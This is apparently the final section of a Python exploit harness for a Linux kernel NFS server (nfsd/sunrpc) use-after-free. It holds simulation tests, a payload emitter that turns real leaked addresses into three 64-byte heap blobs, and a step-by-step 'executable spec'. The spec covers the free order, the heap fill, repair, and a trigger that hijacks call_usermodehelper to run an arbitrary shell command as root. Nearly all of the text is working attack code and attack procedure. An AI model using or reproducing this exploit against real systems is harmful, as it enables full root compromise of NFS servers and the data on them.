    m.put(S, bT)             # shifted: S got T's blob, T got nothing of ours
    m.put(T, bS)
    stS = classify(m, S, lab.SH, t["addr"], bS, xp)
    stT = classify(m, T, lab.SH, t["addr"], bT, xp)
    suite.check(stS[0] != "ours_ok" and stS[1] == "T",
                "shift detected: S holds family T, not layout_S")
    suite.check(stT[1] == "S", "and T holds family S")
    # both are ours and live -> safe to free and rewrite, one OPEN each
    alloc.free(S)
    alloc.free(T)
    suite.check(ex.repair(S, bS) <= 1, "repair(S): kfree + one OPEN")
    suite.check(ex.repair(T, bT) <= 1, "repair(T): kfree + one OPEN")
    suite.eq((m.get(S, CN), m.get(T, CN)), (bS, bT), "shift repaired")

    # --- case 2: a *foreign* object (another conn) landed on a target
    lab2, A2, S2, T2, xp2, ses2, blob2, fl2 = build_singleton(
        page_base=0xFFFF_8883_0001_0000)
    m2 = lab2.m
    y = lab2.new_xprt("Y")
    sy = lab2.new_session(lab2.m.q(ses2 + SE_CLIENT), nslots=4)
    lab2.alloc_chunk(S2, "foreign conn")
    lab2.alloc_conn(S2, y)
    lab2.init_conn(S2, sy)
    ex2 = Exploit(lab2, Alloc64(S2 & ~0xFFF, fl2, policy="cpu"), xp2,
                  T=T2)
    bS2 = layout_S(T2, lab2.SH)
    st, fam = classify(m2, S2, lab2.SH, T2, bS2, xp2)
    suite.eq(st, "foreign", "a foreign conn on the target is classified "
                            "foreign: family A also requires cn_xprt == the "
                            "leaked X")
    try:
        ex2.repair(S2, bS2)
        aborted = False
    except Abort:
        aborted = True
    suite.check(aborted, "the repair loop aborts instead of freeing a live "
                         "foreign object (no kfree was issued)")
    suite.check(S2 not in m2.freed, "S2 is still allocated: nothing corrupted")
    # the leak sees it too, so the trigger is never reached
    tri2, why2 = pick_triple(m2.get(S2 & ~0xFFF, 0x1000), S2 & ~0xFFF)
    suite.check(tri2 is None, "and pick_triple refuses the page: %s"
                % why2[:56])


def sc_repair_refuses_foreign(suite, quiet):
    """Task 5c: never kfree a chunk that is not provably ours and live."""
    lab, A, S, T, xp, ses, blob, freeleft = build_singleton()
    m = lab.m
    bS = layout_S(T, lab.SH, stamp=7)
    m.put(S, bS)
    suite.eq(classify(m, S, lab.SH, T, bS, xp)[0], "ours_ok", "S: ours_ok")
    m.put(T, bytes([0x55]) * CN)
    suite.eq(classify(m, T, lab.SH, T, None, xp), ("foreign", None),
             "all-0x55 chunk: foreign (never freed)")
    m.put(T, layout_T(T, lab.SH, CMD))
    lab.kfree(T)
    st, fam = classify(m, T, lab.SH, T, None, xp)
    suite.eq((st, fam), ("ours_freed", "T"),
             "a freed layout_T is recognised as ours-but-free: no second kfree")
    # our own group_info is recognised before the fill too
    suite.eq(family_of(m.get(S, CN), 0, lab.SH, T), "S", "S after the fill")
    suite.eq(family_of(m.get(T + 0, CN), 0, lab.SH, T), "T", "T after the fill")
    suite.eq(look(bS, 0), lab.SH,
             "layout_S[0..8) == path == a .rodata pointer, which a hardened "
             "freelist pointer can never be")
    f = bytearray(bS)
    f[0:8] = (0x1122_3344_5566_7788).to_bytes(8, "little")
    suite.check(int.from_bytes(bytes(f)[0x38:0x40], "little") == 7,
                "a freed chunk keeps the 0x38 stamp: the first-word test is "
                "mandatory")
    try:
        lab.kfree(T)
        double = True
    except Fault:
        double = False
    suite.check(not double, "the model refuses the double free")
    # and a conn of a foreign xprt is *not* family_A (different xprt)
    lab2 = Lab()
    clp = lab2.new_client()
    y = lab2.new_xprt("Y")
    s2 = lab2.new_session(clp, nslots=4)
    q = 0xFFFF_8881_00B0_0000
    lab2.m.map(q, 0x1000, "slab")
    lab2.alloc_chunk(q + 0x40, "conn")
    lab2.alloc_conn(q + 0x40, y)
    lab2.init_conn(q + 0x40, s2)
    suite.eq(family_of(lab2.m.get(q + 0x40, CN), 0, lab.SH, T), "A",
             "a singleton conn of any xprt looks like family A -- which is "
             "why the address A itself is pinned by the leak, not the shape")


def sc_emitter(suite, quiet):
    """Task 2/6: the exact 3 x 64-byte blobs plus a self-check."""
    xp = 0xFFFF_8880_1A2B_0000
    ses = 0xFFFF_8880_3C4D_0000
    slide = 0x3B00_0000
    sh = KTEXT + slide + OFF_SH
    cumh = KTEXT + slide + OFF_CUMH
    A = 0xFFFF_8881_0030_0140
    S, T = A + CN, A + 2 * CN
    lab, A0, S0, T0, xp0, ses0, blob0, fl0 = build_singleton()
    tri, why = pick_triple(blob0, A0 & ~0xFFF)
    suite.check(tri is not None, "pre-fill page passes pick_triple (%s)" % why)
    pers = persp = ses + SE_CONNS
    bA = layout_A(pers, persp, xp, cumh)
    bS = layout_S(T, sh)
    bT = layout_T(T, sh, CMD)
    lab2 = Lab()
    m = lab2.m
    m.map(A, 0x200, "emit")
    m.put(A, bA)
    m.put(S, bS)
    m.put(T, bT)
    suite.eq(m.q(A + C_U), xp + XP_USERS, "emit: u.list.next == xprt+0x1e0")
    suite.eq(m.q(A + C_U + 8), xp + XP_USERS, "emit: u.list.prev == xprt+0x1e0")
    suite.eq(m.q(A + 0x00), ses + SE_CONNS, "emit: cn_persession.next")
    suite.eq(m.q(A + 0x08), ses + SE_CONNS, "emit: cn_persession.prev")
    suite.eq(m.q(A + C_XPRT), xp, "emit: cn_xprt")
    suite.eq(m.q(A + C_U + 0x10), cumh, "emit: u.callback == exec_work")
    u = A + C_U
    suite.eq(m.q(u + S_PATH), sh, "emit: path")
    suite.eq(m.q(u + S_ARGV), T, "emit: argv")
    suite.eq(m.q(u + S_ENVP), T + 0x18, "emit: envp")
    suite.eq(m.q(u + S_COMPLETE), 0, "emit: complete == 0")
    suite.eq(m.cstr(T + T_CMD), CMD, "emit: cmd")
    suite.check(m.q(A) == ses + SE_CONNS and m.q(A + 8) == ses + SE_CONNS,
                "emit: cn_persession is a valid singleton se_conns node, so a "
                "later session teardown stays graceful")
    suite.check(len(CMD_LONG) <= 28, "a 26-byte command fits (28 max without "
                                     "a T stamp)")
    try:
        layout_T(T, sh, CMD_LONG, stamp=1)
        ok, msg = False, ""
    except ValueError as e:
        ok, msg = True, str(e)
    suite.check(ok, "with a T stamp the command is capped at 20 bytes (%s)"
                % msg)
    print("    A @%#x = %s" % (A, hexblob(bA)))
    print("    S @%#x = %s" % (S, hexblob(bS)))
    print("    T @%#x = %s" % (T, hexblob(bT)))
    return bA, bS, bT


def sc_cmd_variants(suite, quiet):
    """The command string is the entire payload budget."""
    sh = KTEXT + 0x107_53D1
    T = 0xFFFF_8881_0000_0040
    suite.eq(T_CMD, 0x23, "cmd starts at T+0x23 (after \"-c\\0\")")
    suite.eq(len(CMD), 20, "reference cmd is 20 bytes")
    try:
        layout_T(T, sh, b"x" * 29)
        ok = False
    except ValueError:
        ok = True
    suite.check(ok, "29-byte command rejected (T tail is 28 bytes)")
    t28 = layout_T(T, sh, b"x" * 28)
    suite.eq((t28[0x3E], t28[0x3F]), (ord("x"), 0),
             "28-byte command ends at T+0x3e with the NUL at T+0x3f")


def sc_abort_conditions(suite, quiet):
    """Task 6: the assertions to make before each irreversible action."""
    lab, A, S, T, xp, ses, blob, freeleft = build_singleton()
    base = A & ~0xFFF
    tri, _ = pick_triple(blob, base)
    suite.check(tri is not None, "P1: the triple was decided from a fresh leak")
    suite.eq(lab.m.q(A + C_SES), ses, "P2: A->cn_session == the leaked session")
    suite.check(lab.m.q(xp + XP_USERS) == A + C_U
                and lab.m.q(xp + XP_USERS + 8) == A + C_U,
                "P3: the live xpt_users is still {A} (singleton)")
    lab2 = Lab()
    clp = lab2.new_client()
    x2 = lab2.new_xprt("X")
    s2 = lab2.new_session(clp, nslots=4)
    p = 0xFFFF_8881_00A0_0000
    lab2.m.map(p, 0x1000, "slab")
    for c in (p + 0x40, p + 0x80):
        lab2.alloc_chunk(c, "conn")
        lab2.alloc_conn(c, x2)
        lab2.init_conn(c, s2)
    head = x2 + XP_USERS
    suite.check(lab2.m.q(head) != lab2.m.q(head + 8),
                "P4: a second conn on X breaks the singleton test -> abort "
                "before any free (never use BIND_CONN_TO_SESSION on X)")
    m = lab.m
    a, s, t = tri
    bA = layout_A(a["pers"], a["persp"], a["xp"], lab.CUMH)
    bS = layout_S(t["addr"], lab.SH)
    bT = layout_T(t["addr"], lab.SH, CMD)
    ex = Exploit(lab, Alloc64(base, freeleft, policy="cpu"), xp, T=t["addr"])
    for c in (t["addr"], s["addr"], a["addr"]):
        ex.kfree(c)
    ex.fill((bA, bS, bT))
    fresh = m.get(base, 0x1000)
    ok = all(fresh[x & 0xFFF:(x & 0xFFF) + CN] == b
             for x, b in ((A, bA), (S, bS), (T, bT)))
    suite.check(ok, "P5: a fresh leak immediately before close() matches all "
                    "three blobs")
    suite.check(m.q(xp + XP_USERS) == A + C_U,
                "P6: the live head still points at A")
    m.put(S + 0x18, b"\x02")                   # wait = UMH_WAIT_PROC
    suite.check(m.get(S, CN) != bS,
                "P7: one changed byte after the fill is caught by "
                "verify_filled -> do not close(X)")


def verify_filled(m, A, S, T, bA, bS, bT, xp=None):
    """The last gate before close(X): a *fresh* read of the live page.

    Returns (ok, reason).  Three exact 64-byte comparisons plus the live
    xpt_users check -- anything else and the trigger must not be attempted.
    """
    for addr, bl, name in ((A, bA, "A"), (S, bS, "S"), (T, bT, "T")):
        if m.get(addr, CN) != bl:
            return False, "%s (%#x) does not hold its layout" % (name, addr)
    if xp is not None:
        head = xp + XP_USERS
        if m.q(head) != A + C_U or m.q(head + 8) != A + C_U:
            return False, "xpt_users is (%#x,%#x), not {%#x}" % (
                m.q(head), m.q(head + 8), A + C_U)
    if m.q(A + C_U) != (xp + XP_USERS if xp else m.q(A + C_U)) or \
            m.q(A + C_U + 8) != (xp + XP_USERS if xp else m.q(A + C_U + 8)):
        return False, "A->u.list is not the singleton {head}"
    return True, "ok"


SPEC = """
FINAL EXECUTABLE SPEC  (ordering is the whole game)

P  preconditions, all read from the live OOB leak
P1  a 4096-byte leak window contains a kmalloc-64 slab page.  In it find
    o = (A - page) such that o + 0xc0 <= 0x1000 and
      (a) blob[o+0x10] is a heap pointer X, blob[o+0x30] a heap pointer ses,
          blob[o+0x28] a nfsd.ko text pointer, blob[o+0x38] in {0,1};
      (b) blob[o+0x18] == blob[o+0x20] == X + 0x1e0            (singleton)
      (c) blob[o+0x40] and blob[o+0x80] are 14-gid group_infos whose gids are
          exactly our sorted magic set                            (ours, live)
    Any failure: re-groom (new transport / more gid sprays) and re-leak.
P2  blob[o+0x30] == the session we created on X, and X has exactly one conn
    (P1b implies it) -- never BIND_CONN_TO_SESSION on X, never DESTROY_SESSION
    on that session.
P3  the slide is known: cumh = _text+slide+0x9cdc0, sh = _text+slide+0x10753d1.

F  free RPC (one compound, no other kmalloc-64 in it)
    SEQUENCE(session Sx on X) ; PUTFH ; DESTROY_SESSION(vehicle V)
    V's slot[0].sl_cred.cr_group_info = T   -> groups_free(T)
    V's slot[1].sl_cred.cr_group_info = S   -> groups_free(S)
    V's slot[2].sl_cred.cr_principal    = A -> kfree(A)
    (all other cr_* of those slots 0; groups_free only frees when the DRC held
     the last reference -- otherwise nothing happens and we abort here)
    => kmalloc-64 free order T, S, A

G  fill RPC  (same compound is fine, or the next one)
    OPEN(owner name = layout_A)   -> A   (9 assert: free list head)
    OPEN(owner name = layout_S)   -> S
    OPEN(owner name = layout_T)   -> T
    nothing else in the compound may allocate kmalloc-64 (verified: the OPEN
    decode is zero-copy, svcxdr_tmpalloc adds 8 bytes, the openowner slab is a
    private cache; the first kmalloc-64 of an OPEN is the owner-name kmemdup)

R  repair  (repeat until convergence, at most 3 * (1 + 64) OPENs)
    for p in (A, S, T):
        state = classify(p)        # ours_ok | ours_live | ours_freed | foreign
        ours_ok   -> done
        ours_live -> kfree(p) then one OPEN(layout_p)      [single compound]
        ours_freed-> one OPEN(layout_p) only  (NEVER kfree again)
        foreign   -> ABORT, do not touch anything

V  verify (must be the last thing before the trigger)
    ok, why = verify_filled(fresh_leak, A, S, T, bA, bS, bT, X)
    not ok -> GOTO R (or abandon the attempt; never close X)

T  trigger: close(socket of X)
    svc_tcp_recvfrom sees EOF -> set_bit(XPT_CLOSE)  (sunrpc+0x21ae3)
    svc_recv: test $0x4,xpt_flags (sunrpc+0x2feba) -> call svc_delete_xprt
    svc_delete_xprt: XPT_DEAD, xpo_detach, bc_xprt, xpt_list, svc_deferred_
    dequeue, call_xpt_users, svc_xprt_put  (kref 2 -> 1, X survives)
    call_xpt_users: head->next == A+0x18 == head->prev
      -> __list_del_entry_valid(A+0x18) passes
      -> head self-links, A self-links
      -> call *(A+0x28) = call_usermodehelper_exec_work(A+0x18)
      -> testb $0x2, A+0x58 == 0 -> kernel_thread(exec_async, A+0x18, 0x8011)
      -> exec_async: init(A+0x60)==0, path(A+0x40)=="/bin/sh",
         argv(A+0x48)=T, envp(A+0x50)=T+0x18, commit_creds(root),
         kernel_execve("/bin/sh", {"sh","-c",cmd}, {})
    loop re-reads head->next == head -> spin_unlock -> svc_xprt_put

ABORT conditions (each is checked, never assumed)
A1  no triple in the leak                                -> do not free anything
A2  a second conn ever appears on X (head != {A})         -> do not free
A3  a target is classified 'foreign' during R            -> abort, no kfree
A4  classify(p) == 'ours_freed'                          -> never kfree again
A5  verify_filled() != ok                                -> do not close X
A6  kernel_thread()/execve fails -> interior kfree(A+0x18) -> slab corruption:
    there is no recovery, so the trigger must be preceded by A5 and the exec
    must be confirmed by an out-of-band oracle
"""


def spec_print():
    print(SPEC)


SCENARIOS = [
    ("1. head state, singleton walk, isolation", sc_head_state),
    ("2. subprocess_info view + exact deref set", sc_subprocess_view),
    ("2b. kernel_thread failure path", sc_failure_path),
    ("3. svc_delete_xprt order + refcount leak", sc_teardown),
    ("3b. teardown event order", sc_teardown_order),
    ("3c. composed free order of DESTROY_SESSION", sc_free_order),
    ("4. the blob test (accept/reject)", sc_blob_test),
    ("5. fill + trigger end to end", sc_fill_and_trigger),
    ("5b. repair matrix (policies x delays)", sc_repair_matrix),
    ("5c. repair under foreign interference", sc_repair_interference),
    ("5d. repair refuses foreign chunks", sc_repair_refuses_foreign),
    ("6. emitter + round trip", sc_emitter),
    ("6b. command budget", sc_cmd_variants),
    ("6c. abort conditions", sc_abort_conditions),
]


def main(argv):
    if "--spec" in argv and "--emit" not in argv:
        spec_print()
        return 0
    if "--emit" in argv:
        a = int(argv[argv.index("--emit") + 1], 0)
        xp = int(argv[argv.index("--xprt") + 1], 0)
        ses = int(argv[argv.index("--session") + 1], 0)
        slide = int(argv[argv.index("--slide") + 1], 0)
        cmd = CMD
        if "--cmd" in argv:
            cmd = argv[argv.index("--cmd") + 1].encode()
        sh = KTEXT + slide + OFF_SH
        cumh = KTEXT + slide + OFF_CUMH
        pers = int(argv[argv.index("--pers") + 1], 0) if "--pers" in argv \
            else ses + SE_CONNS
        persp = int(argv[argv.index("--persp") + 1], 0) if "--persp" in argv \
            else ses + SE_CONNS
        S, T = a + CN, a + 2 * CN
        bA = layout_A(pers, persp, xp, cumh)
        bS = layout_S(T, sh)
        bT = layout_T(T, sh, cmd)
        print("A @%#x %s" % (a, hexblob(bA)))
        print("S @%#x %s" % (S, hexblob(bS)))
        print("T @%#x %s" % (T, hexblob(bT)))
        print("# xprt=%#x ses=%#x head=%#x se_conns=%#x cumh=%#x sh=%#x"
              % (xp, ses, xp + XP_USERS, ses + SE_CONNS, cumh, sh))
        print("# free order: DESTROY_SESSION with slot[0].cr_group_info=T, "
              "slot[1].cr_group_info=S, slot[2].cr_principal=A")
        print("# fill order: 3 x OPEN(owner name) in the order A, S, T")
        return 0
    quiet = "-q" in argv
    s = Suite()
    old = sys.stdout
    for name, fn in SCENARIOS:
        print("\n######## %s" % name)
        if quiet:
            import io
            sys.stdout = io.StringIO()
        try:
            fn(s, quiet)
        except (Bug, Fault, Abort, AssertionError) as e:
            s.check(False, "%s raised %s: %s" % (name, type(e).__name__, e))
        finally:
            sys.stdout = old
    print("\n%d checks, %d failures" % (s.n, len(s.bad)))
    for b in s.bad:
        print("  FAILED: %s" % b)
    return 1 if s.bad else 0


if __name__ == "__main__":
    sys.exit(main(sys.argv))
